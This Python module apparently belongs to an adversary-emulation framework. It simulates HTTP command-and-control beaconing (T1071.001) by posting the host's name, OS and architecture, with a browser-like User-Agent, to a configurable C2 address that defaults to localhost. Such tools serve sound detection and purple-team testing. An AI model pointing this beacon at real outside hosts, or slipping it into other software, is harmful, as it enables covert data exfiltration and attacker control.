import time
import socket
import platform
import json
from typing import Optional, List, Dict

from modules.base_module import BaseModule, ModuleResult, TechniqueResult

SIM_C2_HOST = "127.0.0.1"
SIM_C2_PORT = 18080

BEACON_HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Cache-Control": "no-cache",
}


class HTTPBeacon(BaseModule):
    name = "http_beacon"
    description = "Simulate HTTP-based C2 beaconing with suspicious user-agent (T1071.001)"
    technique_id = "T1071.001"
    tactic = "Command and Control"
    requires_root = False

    def run(self, target: Optional[str] = None, **kwargs) -> ModuleResult:
        self._start_timer()
        c2_host: str = kwargs.get("c2_host", target or SIM_C2_HOST)
        c2_port: int = int(kwargs.get("c2_port", SIM_C2_PORT))
        beacon_count: int = int(self.config.get("beacon_count", 3))
        beacon_interval: float = float(self.config.get("beacon_interval", 1.0))

        beacons: List[Dict] = []
        for i in range(beacon_count):
            result = self._send_http_beacon(c2_host, c2_port, i)
            beacons.append(result)
            if i < beacon_count - 1:
                time.sleep(beacon_interval)

        success_count = sum(1 for b in beacons if b.get("sent"))
        return self._make_result(
            TechniqueResult.SUCCESS,
            f"Sent {beacon_count} simulated HTTP beacons to {c2_host}:{c2_port} ({success_count} connected)",
            artifacts={
                "c2_endpoint": f"http://{c2_host}:{c2_port}",
                "beacons": beacons,
                "user_agent": BEACON_HEADERS["User-Agent"],
            },
        )

    def _send_http_beacon(self, host: str, port: int, seq: int) -> Dict:
        beacon_data = {
            "id": seq,
            "host": socket.gethostname(),
            "os": platform.system(),
            "arch": platform.machine(),
        }
        payload = json.dumps(beacon_data)
        http_request = (
            f"POST /beacon HTTP/1.1\r\n"
            f"Host: {host}:{port}\r\n"
        )
        for k, v in BEACON_HEADERS.items():
            http_request += f"{k}: {v}\r\n"
        http_request += (
            f"Content-Type: application/json\r\n"
            f"Content-Length: {len(payload)}\r\n"
            f"\r\n"
            f"{payload}"
        )

        result = {"sequence": seq, "sent": False, "response_code": None}
        try:
            with socket.create_connection((host, port), timeout=2) as s:
                s.sendall(http_request.encode())
                response = s.recv(1024).decode("utf-8", errors="ignore")
                result["sent"] = True
                if response.startswith("HTTP/"):
                    result["response_code"] = response.split(" ")[1]
        except (ConnectionRefusedError, socket.timeout, OSError):
            result["sent"] = False
            result["note"] = "C2 listener not running (expected for simulation)"
        return result
